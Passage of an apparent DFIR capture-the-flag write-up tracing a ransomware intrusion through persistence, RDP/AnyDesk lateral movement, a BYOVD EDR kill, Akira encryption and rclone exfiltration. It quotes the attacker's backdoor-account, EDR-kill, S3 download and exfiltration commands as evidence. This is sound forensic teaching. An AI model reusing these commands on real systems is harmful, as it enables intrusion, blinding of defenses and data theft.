* **Manual method:** open `ConsoleHost_history.txt` and search `net user`; confirm in Sysmon 1 (see Q7 — `net1 user Jeffrey Coffe4life /add`). Copy the spelling exactly (`Coffe4life`, one *e* missing).
* **FLARE VM tool:** Notepad++ for the history file; EvtxECmd filter on `net1`/`net.exe`.
* **Pattern:** `net user <name> <pass> /add` followed by `net localgroup administrators <name> /add` is the classic **local backdoor admin** pair.

### Q4 — What version of AnyDesk was installed?
**Answer:** `9.8.3`

*(Same evidence as Q2.)* ![AnyDesk version](evidence/PERS_q2_q4_anydesk_sysmon_sha1_version.png)

* **Concept:** the Sysmon `FileVersion` field is read from the PE version resource, so it is the real product version regardless of the file name.
* **Manual method:** Sysmon Event 1 *Details → FileVersion*; or right-click the binary → *Properties → Details*.
* **FLARE VM tool:** Sysmon / `(Get-Item <file>).VersionInfo`, **Detect It Easy** or **PE-bear** for static PE metadata.
* **Pattern:** a specific RMM version lets you search for the same installer elsewhere and date the attacker's tooling.

### Q5 — What CPU architecture was the AnyDesk installer compiled for?
**Answer:** `pe32_i386`

![i386 note](evidence/PERS_q5_i386_architecture_note.png)
*`i386` is the 32-bit x86 (IA-32) architecture.*

* **Concept:** Amcache (`InventoryApplicationFile`) records a `BinaryType` such as `pe32_i386` (32-bit x86), `pe32_amd64`, or `pe64_amd64`. (AnyDesk's stand-alone executable is commonly a 32-bit PE.)
* **Manual method:** `Amcache.hve` → `Root\InventoryApplicationFile` → find `microsoft_adsk.exe` → `BinaryType`.
* **FLARE VM tool:** `AmcacheParser.exe -f Amcache.hve --csv out` → open the file-entries CSV; or **PE-bear/DIE** on the sample (*Machine = 0x14c*).
* **Pattern:** Amcache = *"this binary existed/ran here"* + SHA1 + path + architecture, even after the file is deleted.

### Q6 — On REBEL-SRV01, when was the backdoor added to the local Administrators group?
**Answer:** `2026-11-06 02:32:43`

![SRV01 admin add time](evidence/PERS_q6_srv01_admin_add_time.png)
*Event XML: `SystemTime = 2026-11-06T02:32:43.9507857Z` (grid shows 08:02:43 local).*

![SRV01 net localgroup](evidence/PERS_q6_srv01_net_localgroup_cmd.png)
*Sysmon Event 1: `"C:\Windows\system32\net.exe" localgroup administrators Jeffrey /add`, user `rebelalliance\domainadmin`.*

* **Concept:** adding a user to the local Administrators group is both a process event (Sysmon 1: `net.exe localgroup`) and a Security event (**4732** – *a member was added to a security-enabled local group*).
* **Manual method:** SRV01 Sysmon → Event 1 with `localgroup administrators`; confirm with Security **4732**; use the **XML view** for the UTC time.
* **FLARE VM tool:** Event Viewer (XML view) or EvtxECmd + Timeline Explorer.
* **Pattern:** the time of `net localgroup administrators … /add` is *when privilege was granted*, not when the account was created — they're often minutes apart.

### Q7 — On REBEL-WS01, when was the backdoor account created?
**Answer:** `2026-11-06 03:15:03`

![WS01 account created](evidence/PERS_q7_ws01_account_created.png)
*Sysmon Event 1 on WS01 (rule *T1136.001 Local Account*): `C:\Windows\system32\net1 user Jeffrey Coffe4life /add`, user `domainadmin`; `UtcTime 2026-11-06 03:15:02.299`.*

* **Concept:** `net.exe` spawns **`net1.exe`** to do the work; Sysmon logs the process start at `03:15:02.299`, and the account object is created in the next second (`03:15:03`, the value accepted by the challenge). The Security log's **4720** on WS01 records the creation itself.
* **Manual method:** WS01 Sysmon Event 1 → `net1 user … /add`; cross-check Security 4720 (and the SAM hive's `F` value timestamps in Registry Explorer).
* **FLARE VM tool:** EvtxECmd/Timeline Explorer; **Registry Explorer** on `SAM` for the account's creation time.
* **Pattern:** *process start ≠ object creation* — a ~1 s gap is normal; use the audit event (4720) for the authoritative time.

---

## 7. ↔️ Lateral Movement

### 📖 Concept
Having admin credentials, the attacker reached **WS01 (10.5.10.30)** over RDP (TCP/3389) and dropped the same renamed **AnyDesk** (`C:\ProgramData\Microsoft_ADsk.exe`). From then on they no longer needed the VPN: AnyDesk's **relay** lets them connect from the internet, and AnyDesk's own trace file records **when**, **from which public IP** and **which AnyDesk ID**. The attacker's VPN IP (`198.51.100.7`) and their real home/ISP IP (`71.205.100.56`) are **different** — the RMM logs are what leak the second one.

Key artifacts: Sysmon **3** (network connection) / Security **4624 type 10**, **BAM/UserAssist** (execution evidence), **AnyDesk `ad.trace`**, **TerminalServices-LocalSessionManager 21/22/25**.

### 🔎 Findings
| # | Finding |
|---|---|
| 1 | RDP into WS01 came from `198.51.100.7` |
| 2 | RMM dropped at `C:\ProgramData\Microsoft_ADsk.exe` |
| 3 | First AnyDesk session accepted at **03:20:18 UTC** |
| 4 | Attacker's public IP in AnyDesk: **71.205.100.56** (AnyDesk ID `1797910228`) |
| 5 | Reconnect to the existing RDP session at **03:21:58 UTC** |

---

### Q1 — What is the source IP of the attacker's RDP login to REBEL-WS01?
**Answer:** `198.51.100.7`

![WS01 RDP source IP](evidence/LAT_q1_ws01_rdp_source_ip.png)
*Sysmon **Event 3** on rebel-WS01: `tcp`, `Initiated = false` (inbound), **SourceIp 198.51.100.7**, SourcePort 63257, **DestinationIp 10.5.10.30, DestinationPort 3389**, user `NT AUTHORITY\NETWORK SERVICE`.*

* **Concept:** `Initiated=false` means WS01 *received* the connection. Destination port 3389 = RDP. The RDP listener runs as `NETWORK SERVICE`, which is why that account appears.
* **Manual method:** WS01 Sysmon → Event 3 → filter `DestinationPort 3389`; or Security **4624 LogonType 10** → *Source Network Address*.
* **FLARE VM tool:** EvtxECmd/Timeline Explorer filtered on `3389`; also `TerminalServices-RemoteConnectionManager` **1149**.
* **Pattern:** inbound 3389 from an IP that isn't a corporate/VPN-pool address = remote access from outside. Here the source is the same `198.51.100.7` seen in the ASA log, which ties WS01 back to Initial Access.

### Q2 — What is the full path of the RMM tool dropped on WS01?
**Answer:** `C:\ProgramData\Microsoft_ADsk.exe`

![BAM entry](evidence/LAT_q2_ws01_rmm_path_bam.png)
*Sysmon **Event 13** (registry value set) on rebel-WS01: `HKLM\System\CurrentControlSet\Services\bam\State\UserSettings\S-1-5-21-…-1105\Device\HarddiskVolume4\ProgramData\Microsoft_ADsk.exe` (UtcTime 2026-11-06 03:47:25).*

* **Concept:** the **Background Activity Moderator (BAM)** key stores the *full path* and last-execution time of every executable a user runs, under that user's SID. SID `…-1105` is **`domainadmin`** (the same SID as the *Subject* in the 4720 account-creation event). `\Device\HarddiskVolume4` is the NT-style path of the system drive (`C:`) on this host.
* **Manual method:** `SYSTEM` hive → `ControlSet001\Services\bam\State\UserSettings\<SID>` (Registry Explorer); also **UserAssist** in `NTUSER.DAT` (the same binary appears there with a run counter).
* **FLARE VM tool:** **Registry Explorer** (BAM bookmark) or Sysmon 13 search for `\bam\`.
* **Pattern:** *BAM/UserAssist/Prefetch/Amcache all answer "did it run?"* — BAM additionally ties the execution to a **specific user SID**.

### Q3 — According to the RMM tool's own logs, when did the attacker first create a remote session on WS01?
**Answer:** `2026-11-06 03:20:18`

![AnyDesk artifacts](evidence/LAT_q3_anydesk_artifacts_folder.png)
*Searching the WS01 triage for `AnyDesk` finds `user.conf`, `system.conf`, `service.conf` and **`ad.trace`** (under `C:\Users\domainadmin\AppData\Roaming\AnyDesk\`).*

![ad.trace first session](evidence/LAT_q3_ad_trace_first_session.png)
*`ad.trace`: at **03:20:18.718** `anynet.any_socket – Accept request from 1797910228 (via relay)`, `app.service – Creating a ANY accept socket`, `Listening on TCP port 7070`.*

* **Concept:** AnyDesk writes a verbose trace of every incoming connection: timestamp (the answer is UTC), the remote **AnyDesk ID** (`1797910228`), and the relay. `connection_trace.txt` (in `%ProgramData%\AnyDesk\`) gives a short who/when list.
* **Manual method:** search the triage for `AnyDesk`; open `ad.trace` / `ad_svc.trace`; search `Accept request`, `Logged in from`.
* **FLARE VM tool:** Notepad++ (search *Find in files* for `Logged in from`).
* **Pattern:** first `Accept request from <ID> (via relay)` = first remote session. The **AnyDesk ID** is a pivot — block it and search other hosts/telemetry for it.

### Q4 — What was the attacker's public IP for the first remote login, according to the RMM's logging?
**Answer:** `71.205.100.56`

![Public IP in ad.trace](evidence/LAT_q4_ad_trace_public_ip.png)
*`anynet.any_socket – Logged in from 71.205.100.56:63879 on relay 2a705639` (03:20:18.970).*

* **Concept:** the relay reports the connecting client's source IP:port. It differs from the VPN source `198.51.100.7`, so the VPN was not the attacker's only network exit — a lead for attribution/abuse reports.
* **Manual method:** same `ad.trace`, search `Logged in from`.
* **FLARE VM tool:** Notepad++ / `Select-String 'Logged in from' ad.trace`.
* **Pattern:** *RMM logs often hold the operator's real IP even when other logs show a VPN/proxy.*

### Q5 — When did the attacker RECONNECT to their existing RDP session on WS01?
**Answer:** `2026-11-06 03:21:58`

![Reconnect Event 25](evidence/LAT_q5_reconnect_event25.png)
*`Microsoft-Windows-TerminalServices-LocalSessionManager/Operational` **Event 25** — `SystemTime = 2026-11-06T03:21:58.2404172Z` (grid shows 08:51:58 local).*

![Reconnect Event 25 XML](evidence/LAT_q5_reconnect_event25_xml.png)
*The same event in the XML view.*

* **Concept:** LocalSessionManager IDs: **21** = logon, **22** = shell start, **23** = logoff, **24** = disconnected, **25** = **session reconnection succeeded**. Reconnecting means a session already existed and the user re-attached to it (as opposed to a fresh logon).
* **Manual method:** open the LocalSessionManager log → filter 25 → read the **XML** `SystemTime`.
* **FLARE VM tool:** Event Viewer (XML tab) or `Get-WinEvent -FilterXPath "*[System[EventID=25]]"`.
* **Pattern:** **21/22 → 24 → 25** is a typical operator cycle (log on, drop, return later); the gaps give you the operator's working hours.

---

## 8. 🛡️ Defense Evasion — BYOVD

### 📖 Concept
**BYOVD (Bring Your Own Vulnerable Driver)**: the attacker brings a legitimately **signed** kernel driver that has an exploitable flaw, loads it as a service, and uses a user-mode loader to send it malicious requests (IOCTLs) that make the kernel **terminate protected security processes** (Defender, Elastic EDR). Because the driver is signed, Windows loads it; because it runs in the kernel, user-mode protections (and PPL) don't stop it.

In this case:
* the driver `HNOs2Ec.sys` and the loader `PCManager.exe` were staged under `C:\Program Files\Honor\PCManager\` — disguised as a *Honor PC Manager* install;
* the attacker downloaded `PCManager.zip` from the **same S3 bucket** (`…/bigmac.io/PCManager.zip`), extracted it, ran `tasklist`, then `PCManager.exe -n <process>` against `elastic-endpoint.exe` and `elastic-agent.exe` (see the history screenshot in Collection Q2);
* the first target logged is **`msmpeng.exe`** (Microsoft Defender), then the Elastic Endpoint service crashes.

> ℹ️ **Date note:** these System/Security events come from the separate `C` collection (`Turkey Triage\C\C\Windows\System32\winevt\logs\…`, computer `rebel-SRV01`) and are dated **2026-11-26**, not 11-06. I report them exactly as the evidence shows; do not mix them into the 11-06 timeline without noting the difference. The driver's exact identity/CVE is not established by the screenshots — hash `HNOs2Ec.sys` and check it at loldrivers.io.

Key artifacts: **System 7045** (service installed), **Security 4688** (process creation + command line), **System 7031/7034** (service crashed), Sysmon **6** (driver load, if present), **Amcache/DriverStore** for the driver hash.

### 🔎 Findings
| # | Finding |
|---|---|
| 1 | Driver service installed/loaded: `2026-11-26 04:28:37 UTC` |
| 2 | Loader: `C:\Program Files\Honor\PCManager\PCManager.exe` |
| 3 | First kill target: `msmpeng.exe` (`PCManager.exe -n msmpeng.exe`) |
| 4 | Elastic Endpoint crash → recovery action: *Run the configured recovery program* |
| 5 | Driver service name: `HNOs2Ec` |

---

### Q1 — When was the signed vulnerable driver first loaded?
**Answer:** `2026-11-26 04:28:37`

![Driver install time](evidence/DEF_q1_driver_install_time.png)
*System **Event 7045** on rebel-SRV01 – XML view: `SystemTime = 2026-11-26T04:28:37.156Z`, EventRecordID 2228 (grid: 09:58:37 local).*

* **Concept:** loading a driver via the Service Control Manager creates a **7045 "A service was installed in the system"** event. For drivers, the `Service File Name` points at the `.sys` and `Service Type` = *kernel mode driver*.
* **Manual method:** `System.evtx` → Event ID **7045** → look for *Service Type: kernel mode driver* with an unusual path (`Program Files\Honor\…`); take the XML UTC time.
* **FLARE VM tool:** Event Viewer (filter 7045) or `Get-WinEvent -FilterXPath "*[System[EventID=7045]]"`; **Sysmon Event 6** gives driver load + signature if available; `driverquery /v` live.
* **Pattern:** *new kernel-mode driver service with a random name, outside `System32\drivers`, started right before EDR processes die* = BYOVD.

### Q2 — What is the full path of the executable that submits the malicious code to the driver?
**Answer:** `C:\Program Files\Honor\PCManager\PCManager.exe`

![PCManager.exe 4688](evidence/DEF_q2_pcmanager_exe_4688.png)
*Security **Event 4688** on rebel-SRV01: *New Process Name* `C:\Program Files\Honor\PCManager\PCManager.exe`, account `REBEL-SRV01\localuser`, mandatory label *High*.*

* **Concept:** the user-mode **loader** opens the driver's device object and sends the IOCTLs. It runs as a normal process, so it appears in process-creation auditing. Here it runs as the local account `localuser` with High integrity.
* **Manual method:** Security → **4688** → filter on `New Process Name` containing `PCManager`; confirm with Prefetch (`PCMANAGER.EXE-*.pf`) and Amcache.
* **FLARE VM tool:** EvtxECmd/Timeline Explorer (search `PCManager`), **PECmd** for Prefetch.
* **Pattern:** the loader is usually a *benign-looking, vendor-named* exe sitting next to the driver in the same folder.

### Q3 — What was the first exe the malicious executable targeted for termination?
**Answer:** `msmpeng.exe`

![msmpeng.exe](evidence/DEF_q3_pcmanager_msmpeng_4688.png)
*Security **Event 4688** (`SystemTime 2026-11-26T04:28:37.0949408Z`): `CommandLine = PCManager.exe -n msmpeng.exe`, parent `C:\Windows\System32\cmd.exe`.*

* **Concept:** `msmpeng.exe` is the **Microsoft Defender Antivirus engine (MsMpEng)**. Killing it first removes the built-in AV before the EDR is attacked. The `-n` switch takes the **process name** to kill; later invocations use `elastic-endpoint.exe` and `elastic-agent.exe` (PSReadLine history).
* **Manual method:** 4688 events in time order around the driver install; read the **Process Command Line** field. *(Requires "Include command line in process creation events" auditing.)*
* **FLARE VM tool:** EvtxECmd/Timeline Explorer, sort by time and read `PayloadData`.
* **Pattern:** the **order of `-n <name>` arguments is the attacker's kill list** — AV first, EDR next.

### Q4 — What corrective action will Windows take after the Elastic Endpoint crash?
**Answer:** `Run the configured recovery program`

![Elastic Endpoint crash](evidence/DEF_q4_elastic_endpoint_7031.png)
*System **Event 7031** (XML view, `2026-11-26T04:29:00.95Z`): `param1 = Elastic Endpoint`, `param2 = 1` (crash count), `param3 = 15000` (ms), `param5 = Run the configured recovery program`.*

* **Concept:** **7031** = *service terminated unexpectedly **and** a recovery action is configured*; **7034** = terminated unexpectedly with *no* recovery action. The message reads *"The Elastic Endpoint service terminated unexpectedly. It has done this 1 time(s). The following corrective action will be taken in 15000 milliseconds: Run the configured recovery program."* A clean stop would be 7036/7040 — an unexpected termination of a security service is the key signal.
* **Manual method:** System → filter **7031/7034** → read `param1` (service) and `param5` (action).
* **FLARE VM tool:** Event Viewer / `Get-WinEvent -FilterXPath "*[System[EventID=7031 or EventID=7034]]"`.
* **Pattern:** *7031/7034 on an EDR/AV service moments after a 7045 for an unknown driver* = the EDR was killed. Three 7031 errors appear in the filtered list (09:58:37, 09:59:00, 09:59:36 local).

### Q5 — What was the service name of the vulnerable kernel driver?
**Answer:** `HNOs2Ec`

![HNOs2Ec service](evidence/DEF_q5_service_hnos2ec_7045.png)
*System **Event 7045**: Service Name `HNOs2Ec`, Service File Name `C:\Program Files\Honor\PCManager\HNOs2Ec.sys`, Service Type *kernel mode driver*, Start Type *demand start*.*

* **Concept:** *Demand start* = started manually (by the loader), not at boot. The service name is random-looking and matches the `.sys` filename.
* **Manual method:** 7045 → read the *Service Name* / *Service File Name*; verify in `SYSTEM` hive → `ControlSet001\Services\HNOs2Ec` (`ImagePath`, `Type=1`).
* **FLARE VM tool:** Event Viewer + **Registry Explorer** (`SYSTEM`).
* **Pattern:** `Service Type: kernel mode driver` + `Program Files\<vendor>\…\*.sys` + random 7-char name = suspicious; scan with LOLDrivers hashes.

---

## 9. 💥 Impact / Ransomware Deployment

### 📖 Concept
The final stage is **Akira ransomware** (`win.exe`). The chain, reconstructed:
1. The attacker, connected to WS01 through AnyDesk, **transferred `win.exe` using AnyDesk's file transfer** (file offer accepted at 03:28:20, download finished **03:28:47**).
2. It landed on WS01 at `C:\ProgramData\win\win.exe` (6,239,893 bytes).
3. With domain admin rights it was **executed from the admin share** `\\10.5.10.30\c$\ProgramData\win\win.exe` on other machines — on DC01 the image path shows as a **UNC path**.
4. Files were encrypted with the **`.akira`** extension and **`akira_readme.txt`** was dropped in every folder; the first encrypted file was on **SRV02 at 03:33:04**. Even Elastic's anti-ransomware canary folder (`aaAntiRansomElastic-DO-NOT-TOUCH…`) got encrypted — the EDR had already been blinded (Defense Evasion).

Key artifacts: **MFT** (created times), **Sysmon 11** (file create with the creating image), **UserAssist** (GUI execution, focus time), **Prefetch**, **AnyDesk `ad.trace`**.

### 🔎 Findings
| # | Finding |
|---|---|
| 1 | Extension: **`.akira`** (note: `akira_readme.txt`) |
| 2 | First encrypted file: **2026-11-06 03:33:04** (SRV02) |
| 3 | Ransomware binary: **`win.exe`** |
| 4 | Launched from **`\\10.5.10.30\c$\ProgramData\win\win.exe`** |
| 5 | Window in focus: **34 s** (WS01 UserAssist) |
| 6 | File size: **6,239,893 bytes** (≈ 5.95 MiB) |
| 7 | AnyDesk download finished: **2026-11-06 03:28:47** |

---

### Q1 — What is the file extension of the encrypted files?
**Answer:** `.akira`

![Ransom note](evidence/IMP_q1_akira_ransom_note.png)
*The ransom note `akira_readme.txt`: demands contact over TOR and threatens publication on the group's leak site.*

* **Concept:** Akira appends `.akira` to the original name (`creds.txt` → `creds.txt.akira`) and drops `akira_readme.txt` into every directory.
* **Manual method:** look at any encrypted file's name, and search the MFT for `akira`.
* **FLARE VM tool:** MFTECmd → Timeline Explorer search `akira`.
* **Pattern:** a ransom-note filename + a new double-extension is the quickest family identifier (then confirm with the note text/leak-site name).

### Q2 — What time was the first file encrypted in the environment?
**Answer:** `2026-11-06 03:33:04` *(on SRV02, after checking all MFTs)*

![First akira in SRV02 MFT](evidence/IMP_q2_srv02_mft_first_akira.png)
*MFTECmd output for SRV02 loaded in Timeline Explorer, filtered on `akira`, sorted ascending: the earliest `Created0x10` is `2026-11-06 03:33:04` (`akira_readme.txt`, `creds.txt.akira`, the `AntiRansomElastic-DO-NOT-TOUCH-…akira` canary files).*

![akira parent paths](evidence/IMP_q2_akira_files_parent_paths.png)
*Parent paths of the encrypted/note files: `\$Recycle.Bin`, `\aaAntiRansomElastic-DO-NOT-TOUCH-…`, `\AdminTools` (`creds.txt.akira`), `\Boot\…`.*

* **Concept:** "first file encrypted" = the **earliest creation time of any `.akira` file across all hosts**. Each host's `$MFT` has its own earliest value; only by comparing **all four** MFTs do you know which host was hit first (SRV02).
* **Manual method:** parse each `$MFT`, search `akira`, sort by *Created* ascending, take the minimum per host, then the minimum overall.
* **FLARE VM tool:** `MFTECmd.exe -f '$MFT' --csv out` for every host → Timeline Explorer → search `akira` → sort.
* **Pattern:** encryption leaves a *burst* of identical timestamps across thousands of files — find the burst's start. Also note the Elastic **canary files** were encrypted: a failed anti-ransomware protection.

### Q3 — What is the name of the ransomware executable?
**Answer:** `win.exe`

![win.exe launched](evidence/IMP_q3_q4_win_exe_unc_launch.png)
*Sysmon **Event 11** (file create) on rebel-DC01 (UtcTime 03:39:12): **Image `\\10.5.10.30\c$\ProgramData\win\win.exe`** created `C:\ProgramData\Microsoft\Vault\akira_readme.txt`, user `rebelalliance\domainadmin`.*

* **Concept:** Sysmon 11 records **which process created a file**. The process that is dropping `akira_readme.txt` everywhere is the ransomware.
* **Manual method:** Sysmon Event 11 → filter `TargetFilename` containing `akira_readme` → read `Image`.
* **FLARE VM tool:** EvtxECmd/Timeline Explorer.
* **Pattern:** *whatever process creates the ransom note is the encryptor.*

### Q4 — What UNC path was the executable launched from?
**Answer:** `\\10.5.10.30\c$\ProgramData\win\win.exe`

*(Same evidence as Q3 — the `Image` field.)* ![UNC launch](evidence/IMP_q3_q4_win_exe_unc_launch.png)

* **Concept:** when an executable is launched directly from a network share, the process `Image` is the **UNC path**. On DC01 it appears as `\\10.5.10.30\c$\ProgramData\win\win.exe`, while on WS01 itself the same file is simply `C:\ProgramData\win\win.exe`. That is why the question warns *"you won't see it as a UNC path on the host that it's staged on."* It also reveals the **staging host (WS01, 10.5.10.30)** and the use of the **`C$` admin share** with domain-admin credentials.
* **Manual method:** Sysmon 1 / 11 `Image` field beginning with `\\`.
* **FLARE VM tool:** Timeline Explorer search `\\10.5.10.30`.
* **Pattern:** *`Image` starting with `\\host\c$\…` = remote execution from a staging server.* Hunt for it on every host to enumerate the victims.

### Q5 — How many seconds was the ransomware window in focus?
**Answer:** `34s`

![UserAssist focus time](evidence/IMP_q5_userassist_focus_time.png)
*Registry Explorer → WS01 `NTUSER.DAT` → `UserAssist`: the `win.exe` row (red box) with **Focus Time 0d 0h 00m 34s**. The `Microsoft_ADsk.exe` (AnyDesk) row is visible higher up in the same list.*

* **Concept:** UserAssist records **GUI program launches** per user: run counter, **focus count**, **focus time** (how long the window had focus) and last-executed time. A 34 s focus on a ransomware binary = it was started interactively.
* **Manual method:** `NTUSER.DAT` → `Software\Microsoft\Windows\CurrentVersion\Explorer\UserAssist\{GUID}\Count` (values are ROT13-encoded; Registry Explorer decodes them).
* **FLARE VM tool:** **Registry Explorer** (UserAssist bookmark) or `RegRipper` `userassist` plugin.
* **Pattern:** UserAssist ≠ command-line launches; it shows *interactive* ones and how long the operator "babysat" the program.

### Q6 — What is the file size (bytes) of the ransomware binary?
**Answer:** `6239893`

![win.exe size](evidence/IMP_q6_win_exe_size.png)
*WS01 `$MFT` (MFTECmd → Timeline Explorer) filtered on `win.exe`: `win.exe`, extension `.exe`, **File Size 6239893**, Created `2026-11-06 03:29:38`. A Prefetch file `WIN.EXE-65A6467F.pf` (created 03:57:09) also exists.*

* **Concept:** the `$MFT` record stores the logical size of every file. The `DWWIN.EXE`/`.mui` WinSxS rows with 2022 dates are unrelated noise — the real one is in `ProgramData\win\` with a 2026 timestamp. The Prefetch entry confirms it executed on WS01.
* **Manual method:** parse `$MFT`, search the exact name, sort by *Created*; use the **Parent Path** column to pick the right one.
* **FLARE VM tool:** MFTECmd + Timeline Explorer; `Get-Item <file> | select Length` if you have the file.
* **Pattern:** when a common name (`win.exe`) matches system files, **filter by date and parent path** — attacker files are the only ones created inside the incident window.

### Q7 — When did the ransomware executable download complete from the remote management tool?
**Answer:** `2026-11-06 03:28:47`

![Download finished](evidence/IMP_q7_anydesk_download_finished.png)
*AnyDesk `ad.trace`: `File offer accepted` (03:28:20) → `app.local_file_transfer – Download started (0)` (03:28:42.902) → **`Download finished`** (03:28:47.528).*

* **Concept:** AnyDesk logs the lifecycle of file transfers (clipboard/file offer → download start → finish). The `win.exe` file record is created on disk about a minute later (`03:29:38`) in the MFT — a plausible gap between the transfer completing and the file landing in its final location; use the AnyDesk time as the transfer-complete answer.
* **Manual method:** `ad.trace` → search `local_file_transfer`.
* **FLARE VM tool:** Notepad++.
* **Pattern:** *RMM tools double as **file-transfer** channels* — their traces tell you what was pushed and when; correlate with MFT creation times.

---

## 10. 📤 Collection / Exfiltration

### 📖 Concept
Before encrypting, the attacker **stole data** from the file server share `\\rebel-SRV01.rebelalliance.local\Share` (double extortion — the ransom note threatens publication). The method:
1. Download `mrc.zip` from the attacker's AWS S3 bucket with PowerShell (`wget` is an alias of `Invoke-WebRequest`).
2. `Expand-Archive` it into `C:\ProgramData\mrc`, then **copy `mrc.exe` into `C:\Windows\System32`** to hide among native binaries.
3. `mrc.exe` is really **rclone** (renamed), a legitimate cloud-sync tool: `mrc copy <share> aws:bigmac.bkt`.
4. The attacker's first two attempts failed; the third used an explicit `--config` file.

Key artifacts: **PSReadLine history**, **MFT** (`$STANDARD_INFORMATION` vs `$FILE_NAME` timestamps), **Amcache/Sysmon hashes**, **VirusTotal**.

### 🔎 Findings
| # | Finding |
|---|---|
| 1 | Shell: **`powershell.exe`** |
| 2 | Tool name on disk: **`mrc.exe`** (original: **`rclone.exe`**) |
| 3 | Source: `https://s3.us-east-1.amazonaws.com/bigmac.io/mrc.zip` |
| 4 | First appeared: **2026-11-06 02:53:38** • into System32: **02:54:49** |
| 5 | First (failed) command: `mrc copy "\\rebel-SRV01.rebelalliance.local\Share" aws:bigmac.bkt --progress --s3-no-check bucket` |
| 6 | SHA256: `033eee51c9ad47c2de2624b6674d355274bcd6cf0027a5f85db4437ba24ae81c` |
| 7 | Data source: `\\rebel-SRV01.rebelalliance.local\Share` |

The full command sequence, as typed (PSReadLine history):

![Collection commands](evidence/COL_q2_mrc_exe_history.png)
*`wget …/PCManager.zip` → `PCManager.exe -n elastic-endpoint.exe` → `wget …/mrc.zip -OutFile mrc.zip` → `Expand-Archive` → `Copy-Item .\mrc\mrc\mrc.exe C:\Windows\System32\mrc.exe` → `mrc version` → `mrc copy …`.*

---

### Q1 — Which command-line interface aided the exfiltration?
**Answer:** `powershell.exe`

*(Evidence: the history file above.)*

* **Concept:** the commands (`wget -OutFile`, `Expand-Archive`, `Copy-Item`, `Import-Module`, `cd \\server\share`) are **PowerShell** cmdlets/aliases, and the file is the **PSReadLine** `ConsoleHost_history.txt` — the history of the *PowerShell console host*. The typos (`Set-MpPrefrence`) show a human typing interactively.
* **Manual method:** open `%APPDATA%\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt` for the compromised profile; confirm with Sysmon 1 (`powershell.exe` parent/child) and 4104.
* **FLARE VM tool:** Notepad++ for the history; EvtxECmd for 4104/Sysmon.
* **Pattern:** `wget`/`curl` aliases + `Expand-Archive` + `Copy-Item` = PowerShell living-off-the-land staging.

### Q2 — What executable was pulled from AWS for collection and exfiltration?
**Answer:** `mrc.exe`

![mrc.exe in history](evidence/COL_q2_mrc_exe_history.png)
*Search for `mrc.exe` in the history: `Copy-Item .\mrc\mrc\mrc.exe C:\Windows\System32\mrc.exe` (red box).*

* **Concept:** the archive `mrc.zip` expands to `\mrc\mrc\mrc.exe` (plus a config); the name is a generic 3-letter label chosen to look innocuous.
* **Manual method:** search the history for `Copy-Item`/`Expand-Archive`; confirm with the MFT (Q4/Q5).
* **FLARE VM tool:** Notepad++ search; Timeline Explorer search `mrc`.
* **Pattern:** a *new, short, meaningless executable name placed in `System32`* is a classic hide-in-plain-sight move.

### Q3 — What is the full download URL?
**Answer:** `https://s3.us-east-1.amazonaws.com/bigmac.io/mrc.zip`

![Download URL](evidence/COL_q3_download_url.png)
*`wget https://s3.us-east-1.amazonaws.com/bigmac.io/mrc.zip -OutFile mrc.zip` (highlighted).*

* **Concept:** the attacker hosts every tool in **one S3 bucket**: `ISF.ps1`, `PCManager.zip`, `mrc.zip` — a single IOC that ties Discovery, Defense Evasion and Collection together.
* **Manual method:** history → search `wget`/`http`; confirm with proxy/DNS logs or browser history if available.
* **FLARE VM tool:** Notepad++; `Select-String 'https?://' ConsoleHost_history.txt`.
* **Pattern:** `*.amazonaws.com/<bucket>/<file>` from a server that never browses the internet = ingress tool transfer (T1105); report the bucket to AWS Abuse.

### Q4 — When did the exfiltration tool first appear on the system?
**Answer:** `2026-11-06 02:53:38`

![mrc.exe MFT timestamps](evidence/COL_q4_q5_mrc_mft_timestamps.png)
*Timeline Explorer → MFTECmd output filtered on `mrc.exe`. The active tab is the **SRV02** MFT export. Row 1: `Last Modified0x30 = 2026-11-06 02:53:38`; row 2: `…02:54:49`. Note `Last Modified0x10 = 2026-11-04 22:51:00` on both — the original ZIP timestamp preserved by extraction.*

* **Concept — `$SI` vs `$FN`:** the MFT keeps two timestamp sets. **`$STANDARD_INFORMATION` (0x10)** is what Explorer shows and what tools/extraction can overwrite (here `Last Modified` still says **Nov 4** – the file's date inside the zip). **`$FILE_NAME` (0x30)** is set by the kernel when the file is created/moved and is much harder to tamper with — it shows when the file **really arrived on this volume**.
* **Manual method:** parse `$MFT`, search `mrc.exe`, read the **`0x30`** columns.
* **FLARE VM tool:** `MFTECmd.exe -f '$MFT' --csv out` → Timeline Explorer, filter `mrc.exe`.
* **Pattern:** *a modified time older than the created time, or an `$SI` that disagrees with `$FN`, = timestomping/copy-preserved timestamps.* Trust `$FN` for "when did it land".

### Q5 — At what UTC time was the tool added to System32?
**Answer:** `2026-11-06 02:54:49`

*(Same screenshot, row 2.)* ![System32 copy](evidence/COL_q4_q5_mrc_mft_timestamps.png)

* **Concept:** the `Copy-Item … C:\Windows\System32\mrc.exe` command creates a **second MFT record** with its own `$FN` time (`02:54:49`), about **71 seconds** after the first copy appeared (`02:53:38`). Filter the **Parent Path** column to confirm which row is in `.\Windows\System32`.
* **Manual method:** same MFT query, check *Parent Path* = `.\Windows\System32`.
* **FLARE VM tool:** Timeline Explorer (add the *ParentPath* column).
* **Pattern:** one binary → **two MFT rows** (staging copy + final copy) is typical; both times matter for the timeline.

### Q6 — What was the full command line of the first (unsuccessful) exfiltration attempt?
**Answer:**
```
mrc copy "\\rebel-SRV01.rebelalliance.local\Share" aws:bigmac.bkt --progress --s3-no-check bucket
```

![First exfil command](evidence/COL_q6_first_exfil_command.png)
*The first `mrc copy …` line (highlighted) ends with `--s3-no-check bucket` — a **space** instead of a hyphen. The next line is the corrected `--s3-no-check-bucket`.*

**The three attempts (human error in action):**
| # | Command (shortened) | Why it matters |
|---|---|---|
| 1 | `mrc copy "\\rebel-SRV01…\Share" aws:bigmac.bkt --progress --s3-no-check bucket` | **Typo** — `--s3-no-check-bucket` was split into the flag `--s3-no-check` plus a stray argument `bucket`, which `rclone copy` doesn't accept → fails |
| 2 | same, with `--s3-no-check-bucket` | Typo fixed; but followed by `ls`, `ls .\mrc\`, `ls .\mrc\mrc\`, `mrc -h` — the operator is hunting for something, most likely because the `aws:` remote isn't defined |
| 3 | `mrc --config .\mrc\mrc\rclone.conf copy "\\rebel-SRV01…\Share" aws:bigmac.bkt --progress --s3-no-check-bucket` | Uses the **bundled `rclone.conf`** that defines the `aws` remote → the working exfil |

